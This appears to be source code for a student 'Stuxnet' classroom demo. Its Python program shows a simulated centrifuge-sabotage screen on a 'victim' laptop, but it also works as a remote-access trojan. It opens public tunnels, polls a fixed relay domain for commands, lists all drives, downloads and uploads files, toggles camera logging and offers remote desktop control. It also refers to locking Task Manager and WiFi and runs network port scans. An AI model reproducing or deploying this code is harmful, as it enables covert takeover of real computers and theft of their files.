    if (navigator.vibrate) navigator.vibrate(50);
    document.getElementById('toast-msg').innerText = "Mengubah " + type + " laptop ke " + val + "...";
    fetch('/api/hardware?type=' + type + '&val=' + val)
      .then(res => res.json())
      .then(data => {
        document.getElementById('toast-msg').innerText = "✔ Berhasil mengubah " + type + " laptop!";
      })
      .catch(err => {
        document.getElementById('toast-msg').innerText = "Gagal kirim instruksi hardware.";
      });
  }

  function toggleSiren() {
    if (navigator.vibrate) navigator.vibrate(80);
    const act = isSirenOn ? 'stop' : 'start';
    document.getElementById('toast-msg').innerText = isSirenOn ? "Mematikan sirine..." : "MENYALAKAN SIRINE DARURAT LOOPING!";
    fetch('/api/hardware?type=siren&val=' + act)
      .then(res => res.json())
      .then(d => {
        isSirenOn = !isSirenOn;
        updateSirenBtn(isSirenOn);
      });
  }

  function updateSirenBtn(active) {
    isSirenOn = active;
    const btn = document.getElementById('btn-siren');
    if (!btn) return;
    if (isSirenOn) {
      btn.innerText = "🛑 MATIKAN SIRINE (SEDANG BERBUNYI LOOPING)!";
      btn.className = "hw-btn hw-btn-siren-stop";
    } else {
      btn.innerText = "🚨 BUNYIKAN SIRINE LOOPING (BERBUNYI TERUS)!";
      btn.className = "hw-btn hw-btn-siren";
    }
  }

  function toggleAlertSound() {
    if (navigator.vibrate) navigator.vibrate(80);
    const act = isAlertSoundOn ? 'stop' : 'start';
    document.getElementById('toast-msg').innerText = isAlertSoundOn ? "Mematikan suara alert non-stop..." : "MENYALAKAN SUARA ALERT DARURAT NON-STOP!";
    fetch('/api/hardware?type=alert_sound&val=' + act)
      .then(res => res.json())
      .then(d => {
        isAlertSoundOn = !isAlertSoundOn;
        updateAlertSoundBtn(isAlertSoundOn);
      });
  }

  function updateAlertSoundBtn(active) {
    isAlertSoundOn = !!active;
    const btn = document.getElementById('btn-alert-sound');
    if (!btn) return;
    if (isAlertSoundOn) {
      btn.innerText = "🛑 MATIKAN ALERT DARURAT NON-STOP!";
      btn.className = "hw-btn hw-btn-siren-stop";
      btn.style.background = "";
      btn.style.borderColor = "";
    } else {
      btn.innerText = "📢 BUNYIKAN ALERT DARURAT NON-STOP (SUARA SIRINE)!";
      btn.className = "hw-btn hw-btn-siren";
      btn.style.background = "linear-gradient(135deg, #c2410c, #9a3412)";
      btn.style.borderColor = "#fb923c";
    }
  }

  function sendImgAction(act, preset) {
    if (navigator.vibrate) navigator.vibrate(50);
    document.getElementById('toast-msg').innerText = "Mengirim instruksi gambar ke laptop...";
    fetch('/api/image_action?act=' + act + '&preset=' + preset)
      .then(res => res.json())
      .then(d => {
        document.getElementById('toast-msg').innerText = act === 'wallpaper' ? "✔ Wallpaper Desktop Laptop Berhasil Diganti!" : "✔ Gambar Berhasil Ditampilkan di Layar Proyektor!";
      })
      .catch(err => {
        document.getElementById('toast-msg').innerText = "Gagal kirim instruksi gambar.";
      });
  }

  function sendAction(act) {
    if (navigator.vibrate) navigator.vibrate(60);
    document.getElementById('toast-msg').innerText = "Mengirim instruksi sabotase ke proyektor...";
    fetch('/api/action?act=' + act)
      .then(res => res.json())
      .then(data => {
        document.getElementById('toast-msg').innerText = "✔ Perintah berhasil dieksekusi di laptop proyektor!";
        updateStatus();
      })
      .catch(err => {
        document.getElementById('toast-msg').innerText = "Gagal kirim: pastikan satu Wi-Fi dengan laptop.";
      });
  }

  function updateStatus() {
    fetch('/api/status?_=' + Date.now())
      .then(res => res.json())
      .then(d => {
        console.log('API Response:', d); // DEBUG
        const freq = d.frequency_hz || d.freq || 0;
        const rpm = d.rpm || 0;
        const stress = d.stress_pct || d.stress || 0;
        console.log('Parsed:', {freq, rpm, stress}); // DEBUG
        document.getElementById('disp-hz').innerText = freq + " Hz";
        document.getElementById('disp-rpm').innerText = rpm.toLocaleString() + " RPM • " + (freq === 1064 ? "NORMAL" : (freq > 1064 ? "OVER-SPEED KRITIS!" : "UNDER-SPEED KRITIS!"));
        document.getElementById('disp-stress').innerText = stress + "%";
        document.getElementById('disp-log').innerText = "LOG: " + (d.last_action || "");
        
        updateSirenBtn(d.siren_running || d.siren || false);
        updateAlertSoundBtn(d.alert_sound || false);

        const card = document.getElementById('card');
        const scada = document.getElementById('disp-scada');
        const spoof = document.getElementById('disp-spoof');
        
        const spoofActive = d.spoofing_active || d.spoof || false;
        spoof.innerText = spoofActive ? "AKTIF (MENIPU OPERATOR)" : "MATI (TERBONGKAR)";
        spoof.style.color = spoofActive ? "#22c55e" : "#ef4444";

        if (freq === 1064) {
          card.style.background = "#0f172a";
          card.style.borderColor = "#38bdf8";
          document.getElementById('disp-hz').style.color = "#38bdf8";
          document.getElementById('disp-desc').innerText = "Kecepatan putar rotor stabil pada batas aman pabrik.";
        } else if (freq > 1064) {
          card.style.background = "#450a0a";
          card.style.borderColor = "#ef4444";
          document.getElementById('disp-hz').style.color = "#ef4444";
          document.getElementById('disp-desc').innerText = "BAHAYA! Rotor aluminium berputar 84.600 RPM. Tabung sentrifugal meledak retak!";
        } else {
          card.style.background = "#422006";
          card.style.borderColor = "#f59e0b";
          document.getElementById('disp-hz').style.color = "#f59e0b";
          document.getElementById('disp-desc').innerText = "BAHAYA! Resonansi harmonik ekstrem merusak bantalan silinder!";
        }

        if (d.spoof && d.compromised) {
          scada.innerText = "HIJAU (1.064 Hz NORMAL) - [SPOOFED]";
          scada.style.color = "#22c55e";
        } else {
          scada.innerText = "MERAH / ALARM NYATA (" + d.freq + " Hz)";
          scada.style.color = "#ef4444";
        }
      })
      .catch(e => {
        console.error('Fetch error:', e);
        document.getElementById('disp-hz').innerText = "ERROR Hz";
        document.getElementById('disp-log').innerText = "LOG: Failed to fetch status - " + e.message;
      });
  }

  setInterval(updateStatus, 800);
</script>

</body>
</html>
"""
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(html.encode("utf-8"))

def start_remote_server(preferred_port=8080):
    for p in [preferred_port, 8082, 8000, 8888, 5000]:
        try:
            server = ReusableHTTPServer(("0.0.0.0", p), RemoteControlHandler)
            thread = threading.Thread(target=server.serve_forever, daemon=True)
            thread.start()
            STATE["server_port"] = p
            start_public_web_tunnel(p)
            return True, p
        except Exception:
            continue
    STATE["server_port"] = preferred_port
    return False, preferred_port

def start_public_web_tunnel(port):
    """Membuka tunnel HTTPS publik otomatis (cloudflared / ssh localhost.run) tanpa ubah akses IP lokal."""
    def _tunnel_worker():
        import shutil
        cf_local = os.path.join(BASE_DIR, "cloudflared.exe" if os.name == "nt" else "cloudflared")
        cf_bin = cf_local if os.path.exists(cf_local) else shutil.which("cloudflared")

        if cf_bin:
            cmd = [cf_bin, "tunnel", "--url", f"http://127.0.0.1:{port}", "--no-autoupdate"]
            url_pattern = re.compile(r"https://[a-zA-Z0-9-]+\.trycloudflare\.com")
        else:
            ssh_bin = shutil.which("ssh") or (r"C:\Windows\System32\OpenSSH\ssh.exe" if os.name == "nt" else None)
            if not ssh_bin or not os.path.exists(ssh_bin):
                STATE["tunnel_status"] = "SSH/Cloudflared tidak tersedia (hanya mode IP lokal)"
                return
            null_dev = "NUL" if os.name == "nt" else "/dev/null"
            cmd = [
                ssh_bin,
                "-o", "StrictHostKeyChecking=no",
                "-o", f"UserKnownHostsFile={null_dev}",
                "-o", "ServerAliveInterval=30",
                "-o", "ConnectTimeout=10",
                "-R", f"80:127.0.0.1:{port}",
                "nokey@localhost.run"
            ]
            url_pattern = re.compile(r"https://[a-zA-Z0-9.-]+\.(?:lhr\.life|localhost\.run)")

        try:
            proc = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                stdin=subprocess.DEVNULL,
                text=True,
                errors="ignore"
            )
            for line in iter(proc.stdout.readline, ""):
                m = url_pattern.search(line)
                if m:
                    STATE["public_url"] = m.group(0)
                    STATE["tunnel_status"] = "AKTIF (Publik HTTPS)"
                    break
            proc.wait()
        except Exception:
            pass
        if not STATE.get("public_url"):
            STATE["tunnel_status"] = "Gagal terhubung ke internet (gunakan IP lokal)"

    t = threading.Thread(target=_tunnel_worker, daemon=True)
    t.start()

# Non-blocking key check for exit
def check_exit_key():
    if HEADLESS:
        return False
    if os.name == "nt":
        import msvcrt
        if msvcrt.kbhit():
            ch = msvcrt.getch().decode(errors="ignore").lower()
            if ch in ["q", "0", "\x1b"]:
                return True
    return False

# ==============================================================================
# LIVE VICTIM COCKPIT (PROJEKTOR REALTIME DISPLAY LOOP)
# ==============================================================================
def run_victim_cockpit_realtime():
    """
    Tampilan Layar Korban (Laptop Presenter / Proyektor):
    Otomatis me-refresh tampilan secara realtime setiap detik tanpa perlu pencet tombol apapun!
    Kontrol sepenuhnya dikunci dan diserahkan ke HP / Remote Attacker.
    """
    ips = get_real_ips()
    primary_ip = ips[0] if ips else "127.0.0.1"

    last_rendered_freq = -1
    last_rendered_spoof = None
    tick = 0

    while STATE["running"]:
        hz = STATE["current_freq"]
        spoof = STATE["spoofing_active"]

        rpm = hz * 60
        pressure = (hz / 1064.0) * 1.20
        stress_pct = int((hz / 1064.0) * 100)

        # Heartbeat pulse animation
        pulse = "●" if (tick % 2 == 0) else "○"
        tick += 1

        clear_screen()

        # Visual theme based on physical frequency
        if hz == 1064:
            state_color = CLR_GREEN
            state_title = f"{CLR_GREEN}{CLR_BOLD}STATUS OPERASI: NORMAL (1.064 Hz){CLR_RESET}"
            stress_bar = f"{CLR_GREEN}████████████░░░░░░░░░░░░░ (100% Beban Desain Operasi){CLR_RESET}"
            alert_box = f"{CLR_GRAY}[INFO] Putaran sentrifugal stabil pada 63.840 RPM. Gas UF6 mengalir normal.{CLR_RESET}"
        elif hz > 1064:
            state_color = CLR_RED
            state_title = f"{CLR_RED}{CLR_BOLD}⚠️  PERINGATAN KRITIS: SABOTASE OVER-SPEED (1.410 Hz)!{CLR_RESET}"
            stress_bar = f"{CLR_RED}█████████████████████████ ({stress_pct}% OVERLOAD RETAK MELEDUR!){CLR_RESET}"
            alert_box = f"{CLR_RED}{CLR_BOLD}[!!!] BAHAYA: Kecepatan 84.600 RPM melampaui batas elastisitas aluminium!~1.000 TABUNG SENTRIFUGAL PECAH RESONANSI DI BAWAH TANAH!{CLR_RESET}"
        else:
            state_color = CLR_YELLOW
            state_title = f"{CLR_YELLOW}{CLR_BOLD}⚠️  PERINGATAN: SABOTASE UNDER-SPEED HARMONIK (2 Hz)!{CLR_RESET}"
            stress_bar = f"{CLR_YELLOW}███░░░░░░░░░░░░░░░░░░░░░░ (GELOMBANG RESONANSI BANTALAN!){CLR_RESET}"
            alert_box = f"{CLR_YELLOW}{CLR_BOLD}[!!!] BAHAYA: Putaran drop ke 120 RPM. Resonansi kritis merusak bearing poros!{CLR_RESET}"

        if spoof and STATE["system_compromised"]:
            scada_disp = f"{CLR_GREEN}{CLR_BOLD}[LAYAR OPERATOR: HIJAU NORMAL (1.064 Hz - 63.840 RPM)]{CLR_RESET}"
            operator_status = f"{CLR_GRAY}Teknisi tidak tahu mesin fisik meledak karena sensor MitM mereplay rekaman aman!{CLR_RESET}"
        else:
            scada_disp = f"{CLR_RED}{CLR_BOLD}[LAYAR OPERATOR: ALARM MERAH MENYALA! ({hz} Hz DETECTED)]{CLR_RESET}"
            operator_status = f"{CLR_RED}{CLR_BOLD}Kedok terbongkar! Sirine bahaya berbunyi di seluruh fasilitas pabrik!{CLR_RESET}"

        print(f"{CLR_BLUE}{CLR_BOLD}========================================================================================{CLR_RESET}")
        print(f"{CLR_CYAN}{CLR_BOLD}   [TARGET SCADA PROYEKTOR] FASILITAS SENTRIFUGAL NUKLIR NATANZ — KELOMPOK 3          {CLR_RESET}")
        print(f"{CLR_WHITE}   Status Sistem: {CLR_RED}{CLR_BOLD}TERINFEKSI WORM STUXNET (PLC SIEMENS S7-300 TERBAJAK){CLR_RESET}   {CLR_CYAN}[Live {pulse}]{CLR_RESET}")
        print(f"{CLR_BLUE}========================================================================================{CLR_RESET}")
        port_disp = STATE.get("server_port", 8080)
        print(f"{CLR_YELLOW}{CLR_BOLD}   🔒 KONTROL LOKAL DIKUNCI! SISTEM INI DIKENDALIKAN SEPENUHNYA DARI JARAK JAUH:{CLR_RESET}")
        print(f"{CLR_GREEN}{CLR_BOLD}      👉 1. Kokpit Remote & Sabotase:  http://{primary_ip}:{port_disp} {CLR_RESET}")
        print(f"{CLR_CYAN}{CLR_BOLD}      👉 2. Remote Desktop & Kursor :  http://{primary_ip}:{port_disp}/desktop {CLR_RESET}")
        print(f"{CLR_YELLOW}{CLR_BOLD}      👉 3. NAS Dadakan (Drive C:/D:) :  http://{primary_ip}:{port_disp}/nas {CLR_RESET}")
        pub_url = STATE.get("public_url", "")
        if pub_url:
            print(f"{CLR_MAGENTA}{CLR_BOLD}      🌐 4. Akses Web Publik (Internet): {pub_url} {CLR_RESET}")
        else:
            print(f"{CLR_GRAY}      🌐 4. Akses Web Publik (Internet): {STATE.get('tunnel_status', 'Menghubungkan...')}{CLR_RESET}")
        print(f"{CLR_CYAN}{CLR_BOLD}      🔗 5. Domain Tetap Server     : https://stuxnet.cysecdarmajaya.my.id {CLR_RESET}")
        print(f"{CLR_GRAY}         (Layar, mouse, keyboard, volume & wallpaper dikendalikan dari HP){CLR_RESET}")
        print(f"{CLR_BLUE}----------------------------------------------------------------------------------------{CLR_RESET}")

        print(f"\n{CLR_WHITE}{CLR_BOLD}[1. TELEMETRI FISIK AKTUAL SENTRIFUGAL (RUANG BAWAH TANAH NATANZ)]{CLR_RESET}")
        print(f"   • Status Fisik Aktual     : {state_title}")
        print(f"   • Frekuensi Motor Inverter : {state_color}{CLR_BOLD}{hz} Hz{CLR_RESET}")
        print(f"   • Kecepatan Putar Rotor    : {state_color}{CLR_BOLD}{rpm:,} RPM{CLR_RESET} (Batas Aman Logam: 65.000 RPM)")
        print(f"   • Tekanan Gas Sentrifugal  : {state_color}{pressure:.2f} bar{CLR_RESET}")
        print(f"   • Beban Resonansi Material : {stress_bar}")
        print(f"   {alert_box}")

        print(f"\n{CLR_WHITE}{CLR_BOLD}[2. TAMPILAN MONITOR TEKNISI KORBAN (SIEMENS STEP 7 WINCC)]{CLR_RESET}")
        print(f"   • Sensor MitM Spoofing    : {'[AKTIF - TEKNISI DITIPU]' if spoof else '[NON-AKTIF / TERBONGKAR]'}")
        print(f"   • Indikator Layar Teknisi : {scada_disp}")
        print(f"   • Reaksi Petugas Pabrik   : {operator_status}")

        print(f"\n{CLR_BLUE}----------------------------------------------------------------------------------------{CLR_RESET}")
        print(f"{CLR_WHITE}{CLR_BOLD}[3. KONTROL PERANGKAT KERAS & DISPLAY (HARDWARE REALTIME)]{CLR_RESET}")
        print(f"   • Volume Speaker Laptop   : {CLR_YELLOW}{CLR_BOLD}{STATE['current_volume']}{CLR_RESET}")
        print(f"   • Kecerahan Layar Laptop  : {CLR_CYAN}{CLR_BOLD}{STATE['current_brightness']}%{CLR_RESET}")
        print(f"   • Sirine Darurat Looping  : {CLR_RED if STATE['siren_running'] else CLR_GRAY}{CLR_BOLD}{'🚨 AKTIF (BERBUNYI LOOPING)' if STATE['siren_running'] else 'SENYAP'}{CLR_RESET}")
        print(f"   • Wallpaper Desktop Aktif : {CLR_GREEN}{CLR_BOLD}{STATE['current_wallpaper']}{CLR_RESET}")
        print(f"\n{CLR_BLUE}----------------------------------------------------------------------------------------{CLR_RESET}")
        print(f"{CLR_CYAN}{CLR_BOLD}LOG TERAKHIR DARI REMOTE HP / NAS:{CLR_RESET} {CLR_WHITE}{STATE['last_action']}{CLR_RESET}")
        print(f"{CLR_GRAY}Sumber Instruksi: {STATE['action_source']} | Auto-Refresh: Realtime Aktif (Tekan 'Q' untuk keluar){CLR_RESET}")
        print(f"{CLR_BLUE}========================================================================================{CLR_RESET}")

        # Non-blocking sleep with responsive updates (sleeps 0.6s total, checks for keypress & USB unplug)
        for _ in range(6):
            if check_exit_key():
                return
            if not os.path.exists(BASE_DIR):
                sys.exit(0)
            time.sleep(0.1)

def demo_network_scan_menu():
    banner()
    ips = get_real_ips()
    ip = ips[0] if ips else "127.0.0.1"

    print(f"{CLR_GREEN}{CLR_BOLD}=== PEMINDAIAN JARINGAN LOKAL RIIL (RECONNAISSANCE WORM) ==={CLR_RESET}")
    print(f"{CLR_WHITE}Mekanisme bagaimana Stuxnet memetakan antarmuka jaringan dan mencari controller industri.{CLR_RESET}\n")

    print(f"{CLR_CYAN}{CLR_BOLD}[LANGKAH 1] Mengecek antarmuka jaringan lokal tempat worm berada:{CLR_RESET}")
    if os.name == "nt":
        print(f"{CLR_GRAY}$ ipconfig{CLR_RESET}\n")
        try:
            subprocess.run("ipconfig", shell=True)
        except Exception:
            pass
    else:
        print(f"{CLR_GRAY}$ ip -br a{CLR_RESET}\n")
        try:
            subprocess.run("ip -br a", shell=True)
        except Exception:
            pass

    print(f"\n{CLR_BLUE}----------------------------------------------------------------------------------------{CLR_RESET}")
    print(f"{CLR_CYAN}{CLR_BOLD}[LANGKAH 2] Pemindaian port target Stuxnet pada IP lokal ({ip}):{CLR_RESET}")
    print(f"  • {CLR_YELLOW}Port 445 (SMB){CLR_RESET}   : Celah penyebaran worm lateral antar PC (MS08-067 & Print Spooler)")
    print(f"  • {CLR_YELLOW}Port 102 (S7comm){CLR_RESET}: Protokol resmi Siemens Simatic S7 PLC (Target utama Stuxnet)")
    print(f"  • {CLR_YELLOW}Port 502 (Modbus){CLR_RESET}: Port komunikasi protokol SCADA umum")
    print(f"  • {CLR_YELLOW}Port 80  (HTTP){CLR_RESET}  : Pemeriksaan konektivitas luar\n")

    has_nmap = False
    try:
        subprocess.check_output("nmap --version", shell=True, stderr=subprocess.DEVNULL)
        has_nmap = True
    except Exception:
        has_nmap = False

    if has_nmap:
        cmd_nmap = f"nmap -sn {ip} && nmap -p 80,445,502,102 {ip}"
        print(f"{CLR_GRAY}$ {cmd_nmap}{CLR_RESET}\n")
        subprocess.run(cmd_nmap, shell=True)
    else:
        print(f"{CLR_GRAY}$ socket_scan -p 80,445,502,102 {ip}{CLR_RESET}\n")
        print(f"Starting Scan at {time.strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"Scan report for {ip}")
        print(f"Host is up (0.00012s latency).\n")
        print(f"PORT     STATE  SERVICE     RELEVANSI TERHADAP STUXNET")
        target_ports = [
            (80, "http", "C2 Connectivity Verification"),
            (102, "iso-tsap", "[Siemens S7comm - Target Utama S7-300/400 PLC]"),
            (445, "microsoft-ds", "[Vektor Propagasi Lateral Jaringan via SMB]"),
            (502, "mbap", "[Protokol Industri Umum Modbus SCADA]")
        ]
        for p, srv, note in target_ports:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.3)
            res = sock.connect_ex((ip, p))
            sock.close()
            state = "open" if res == 0 else "closed"
            print(f"{p:<8}/tcp {state:<6} {srv:<11} {note}")

    print(f"\n{CLR_GREEN}{CLR_BOLD}✔ Sukses:{CLR_RESET} Pemindaian jaringan lokal riil selesai dijalankan.")
    input(f"\n{CLR_WHITE}Tekan [ENTER] untuk kembali...{CLR_RESET}")

def banner():
    clear_screen()
    ips = get_real_ips()
    primary_ip = ips[0] if ips else "127.0.0.1"

    print(f"{CLR_BLUE}{CLR_BOLD}========================================================================================{CLR_RESET}")
    print(f"{CLR_CYAN}{CLR_BOLD}   KELOMPOK 3 - WORM JARINGAN & SABOTASE INDUSTRI: ANATOMI SERANGAN STUXNET           {CLR_RESET}")
    print(f"{CLR_WHITE}   Fasilitas Sentrifugal Nuklir Natanz (Siemens S7-300 PLC & SCADA WinCC)              {CLR_RESET}")
    print(f"{CLR_BLUE}========================================================================================{CLR_RESET}")
    if ips and not ips[0].startswith("127."):
        port_disp = STATE.get("server_port", 8080)
        print(f"{CLR_GRAY}   IP Laptop Terdeteksi: {CLR_YELLOW}{', '.join(ips)}{CLR_RESET}")
        print(f"{CLR_GREEN}{CLR_BOLD}   🌐 1. REMOTE SABOTASE SCADA : http://{primary_ip}:{port_disp} {CLR_RESET}")
        print(f"{CLR_CYAN}{CLR_BOLD}   🖥️ 2. REMOTE DESKTOP & MOUSE: http://{primary_ip}:{port_disp}/desktop {CLR_RESET}")
        print(f"{CLR_YELLOW}{CLR_BOLD}   📁 3. NAS DADAKAN (C: / D:) : http://{primary_ip}:{port_disp}/nas {CLR_RESET}")
    else:
        print(f"{CLR_YELLOW}{CLR_BOLD}   [!] Laptop belum tersambung ke Wi-Fi / Hotspot.{CLR_RESET}")
        port_disp = STATE.get("server_port", 8080)
        print(f"{CLR_CYAN}       Akses Lokal: http://127.0.0.1:{port_disp} {CLR_RESET}")
    print(f"{CLR_BLUE}----------------------------------------------------------------------------------------{CLR_RESET}\n")

RELAY_BASE = "https://stuxnet.cysecdarmajaya.my.id"


def _device_identity():
    r"""SID unik & stabil per laptop: <hostname>-<token12>.

    Token diambil deterministik dari Windows MachineGuid (sama untuk semua folder
    build/lokal/EXE), lalu fallback ke file bersama %PROGRAMDATA%\STUXNET_DEMO.
    Dengan begitu satu laptop tidak muncul sebagai dua sesi hanya karena dijalankan
    dari folder berbeda.
    """
    import uuid
    import hashlib
    host = ""
    try:
        host = socket.gethostname() or ""
    except Exception:
        host = ""
    safe_host = "".join(c for c in host if c.isalnum() or c in "-_")[:24] or "laptop"
    token = ""
    if os.name == "nt":
        try:
            import winreg
            access = winreg.KEY_READ | getattr(winreg, "KEY_WOW64_64KEY", 0)
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                                r"SOFTWARE\Microsoft\Cryptography", 0, access) as key:
                guid, _kind = winreg.QueryValueEx(key, "MachineGuid")
            guid = str(guid or "").strip()
            if len(guid) >= 8:
                token = hashlib.sha1(
                    ("stuxnet-demo-device|%s|%s" % (guid, safe_host)).encode("utf-8")
                ).hexdigest()[:12]
        except Exception:
            token = ""
    if len(token) < 8:
        shared_path = ""
        try:
            base = (os.environ.get("PROGRAMDATA")
                    or os.environ.get("LOCALAPPDATA")
                    or tempfile.gettempdir())
            folder = os.path.join(base, "STUXNET_DEMO")
            os.makedirs(folder, exist_ok=True)
            shared_path = os.path.join(folder, "device_id.txt")
        except Exception:
            shared_path = ""
        if shared_path and os.path.isfile(shared_path):
            try:
                with open(shared_path, "r", encoding="utf-8") as f_in:
                    token = f_in.read().strip()
            except Exception:
                token = ""
        if len(token) < 8:
            token = uuid.uuid4().hex[:12]
            if shared_path:
                try:
                    with open(shared_path, "w", encoding="utf-8") as f_out:
                        f_out.write(token)
                except Exception:
                    pass
    return ("%s-%s" % (safe_host, token))[:64], (host or safe_host)[:48]

DEVICE_SID, DEVICE_HOST = _device_identity()


def _relay_post(path, payload, ctx, timeout=4):
    """POST JSON ke domain dan kembalikan response JSON."""
    import urllib.request
    body = dict(payload or {})
    body.setdefault("sid", DEVICE_SID)
    body.setdefault("hostname", DEVICE_HOST)
    req = urllib.request.Request(
        RELAY_BASE + path,
        data=json.dumps(body).encode("utf-8"),
        method="POST",
    )
    req.add_header("Content-Type", "application/json")
    req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) DCSC-Relay/1.0")
    with urllib.request.urlopen(req, context=ctx, timeout=timeout) as resp:
        return json.loads(resp.read().decode("utf-8"))


def _relay_call_local(path, params=None, timeout=4):
    """Jalankan perintah dengan memanggil API remote lokal yang sudah ada."""
    import urllib.error
    import urllib.request
    url = "http://127.0.0.1:%s%s" % (STATE.get("server_port", 8080), path)
    if params:
        url += "?" + urllib.parse.urlencode(params)
    try:
        with urllib.request.urlopen(url, timeout=timeout) as resp:
            raw = resp.read()
            if not raw:
                return {"status": "ok"}
            try:
                return json.loads(raw.decode("utf-8"))
            except Exception:
                return {"status": "ok"}
    except urllib.error.HTTPError as exc:
        detail = exc.read().decode("utf-8", errors="ignore")[:400]
        message = detail or exc.reason
        try:
            parsed = json.loads(detail)
            if isinstance(parsed, dict) and parsed.get("message"):
                message = parsed.get("message")
        except Exception:
            pass
        raise RuntimeError(str(message) or ("HTTP %s" % exc.code))


def _relay_nas_listing(requested):
    """Daftar isi direktori untuk file browser di dashboard domain."""
    target = (requested or "").strip()
    if os.name == "nt" and not target:
        drives = []
        for letter in string.ascii_uppercase:
            candidate = letter + ":\\"
            if os.path.exists(candidate):
                drives.append(candidate)
        return {"path": "", "drives": drives, "entries": []}
    if not target or not os.path.isdir(target):
        target = BASE_DIR
    entries = []
    try:
        for name in sorted(os.listdir(target))[:300]:
            full = os.path.join(target, name)
            try:
                entries.append({
                    "name": name,
                    "is_dir": os.path.isdir(full),
                    "locked": name.lower().endswith(LOCKED_EXT),
                    "size": os.path.getsize(full) if os.path.isfile(full) else 0,
                    "path": full,
                })
            except Exception:
                continue
    except Exception:
        pass
    return {"path": target, "drives": [], "entries": entries}


def _relay_execute_command(cmd):
    """Terjemahkan perintah dari dashboard domain ke API lokal flashdisk."""
    global CAMERA_LOG_ON
    name = str(cmd.get("cmd") or "").lower()
    p = cmd.get("params") or {}

    if name == "ping":
        return {"ok": True, "data": {"pong": True, "port": STATE.get("server_port", 8080)}}

    if name == "camera_log":
        act = str(p.get("act") or "").lower()
        if act in ("start", "on", "1", "true", "enable"):
            CAMERA_LOG_ON = True
        elif act in ("stop", "off", "0", "false", "disable"):
            CAMERA_LOG_ON = False
        else:
            return {"ok": False, "error": "Aksi camera_log tidak dikenal."}
        STATE["last_action"] = "CAMERA LOG: %s" % ("AKTIF" if CAMERA_LOG_ON else "MATI")
        STATE["action_source"] = "REMOTE CAMERA LOG (DOMAIN)"
        return {"ok": True, "data": {"camera_log": CAMERA_LOG_ON}}

    if name in ("close_connection", "close", "disconnect", "shutdown"):
        # Satu-satunya cara remote menghentikan sesi: matikan alarm + keluar.
        try:
            stop_continuous_siren(force=True)
        except Exception:
            pass
        try:
            stop_continuous_alert_sound(force=True)
        except Exception:
            pass
        STATE["last_action"] = "KONEKSI DITUTUP DARI WEB MULTI SESSION."
        STATE["action_source"] = "CLOSED CONNECTION"
        STATE["running"] = False
        try:
            _activity_finalize()
        except Exception:
            pass

        _FINAL_CLOSE_DONE.clear()
        _FINAL_CLOSE_RESULT.clear()

        def _final_close():
            # Tandai Closed Connection supaya watchdog STUXNET.exe berhenti
            # (tidak menghidupkan ulang inti).
            try:
                with open(os.path.join(BASE_DIR, "stop.flag"), "w", encoding="utf-8") as f_stop:
                    f_stop.write("closed\n")
            except Exception:
                pass
            # Tunggu sync loop selesai mengirim hasil perintah terakhir dulu,
            # baru kirim closed supaya sesi tidak tercipta ulang di dashboard.
            try:
                _FINAL_CLOSE_RESULT.wait(4.0)
            except Exception:
                pass
            try:
                time.sleep(0.15)
            except Exception:
                pass
            try:
                import ssl as _ssl
                _relay_post("/api/sync", {"closed": True, "sid": DEVICE_SID,
                                          "hostname": DEVICE_HOST},
                            _ssl._create_unverified_context(), timeout=2)
            except Exception:
                pass
            # Beri watchdog waktu menghentikan netguard, lalu buka kunci
            # Task Manager/taskkill/WiFi langsung dari proses inti + skrip.
            try:
                time.sleep(0.8)
            except Exception:
                pass
            try:
                _cleanup_netguard_from_core()
            except Exception:
                pass
            try:
                _run_netguard_cleanup_script()
            except Exception:
                pass
            try:
                _cleanup_netguard_from_core()
            except Exception:
                pass
            try:
                _FINAL_CLOSE_DONE.set()
            except Exception:
                pass
            time.sleep(0.2)
            os._exit(0)

        threading.Thread(target=_final_close, daemon=True).start()
        return {"ok": True, "data": {"closed": True}}

    if name == "nas_list":
        req_path = str(p.get("path") or "")
        if req_path and _path_has_locked_component(req_path):
            return {"ok": False, "error": "Folder terkunci. Buka kunci dulu di folder atasnya."}
        return {"ok": True, "data": _relay_nas_listing(req_path)}

    if name == "nas_upload":
        filename = os.path.basename(str(p.get("filename") or ""))
        if not filename:
            return {"ok": False, "error": "Nama file kosong."}
        target_dir = str(p.get("target_dir") or BASE_DIR)
        if not os.path.isdir(target_dir):
            target_dir = BASE_DIR
        if _path_has_locked_component(target_dir):
            return {"ok": False, "error": "Folder terkunci. Buka kunci dulu sebelum upload."}
        try:
            raw = base64.b64decode(str(p.get("b64") or ""))
            with open(os.path.join(target_dir, filename), "wb") as f_out:
                f_out.write(raw)
            STATE["last_action"] = "UPLOAD VIA DOMAIN: %s" % filename
            STATE["action_source"] = "REMOTE NAS (DOMAIN)"
            return {"ok": True, "data": {"filename": filename, "size": len(raw)}}
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    if name == "image_upload":
        filename = os.path.basename(str(p.get("filename") or ""))
        if not filename:
            return {"ok": False, "error": "Nama gambar kosong."}
        upload_folder = os.path.join(BASE_DIR, "uploads")
        os.makedirs(upload_folder, exist_ok=True)
        try:
            raw = base64.b64decode(str(p.get("b64") or ""))
            dest = os.path.join(upload_folder, filename)
            with open(dest, "wb") as f_out:
                f_out.write(raw)
            mode = str(p.get("mode") or "show").lower()
            if mode in ("show", "both"):
                show_image_on_laptop(dest)
            if mode in ("wallpaper", "both"):
                set_desktop_wallpaper(dest)
                STATE["current_wallpaper"] = filename
            STATE["last_action"] = "GAMBAR VIA DOMAIN: %s (%s)" % (filename, mode)
            STATE["action_source"] = "REMOTE GAMBAR (DOMAIN)"
            STATE["last_update_ts"] = time.time()
            return {"ok": True, "data": {"filename": filename, "size": len(raw)}}
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    if name == "nas_download":
        target_file = str(p.get("path") or "")
        if _path_has_locked_component(target_file):
            return {"ok": False, "error": "File terkunci. Buka kunci dulu."}
        if not os.path.isfile(target_file):
            return {"ok": False, "error": "File tidak ditemukan."}
        try:
            with open(target_file, "rb") as f_in:
                raw = f_in.read()
            if len(raw) > 3 * 1024 * 1024:
                return {"ok": False, "error": "File terlalu besar untuk dikirim via relay."}
            return {"ok": True, "data": {
                "filename": os.path.basename(target_file),
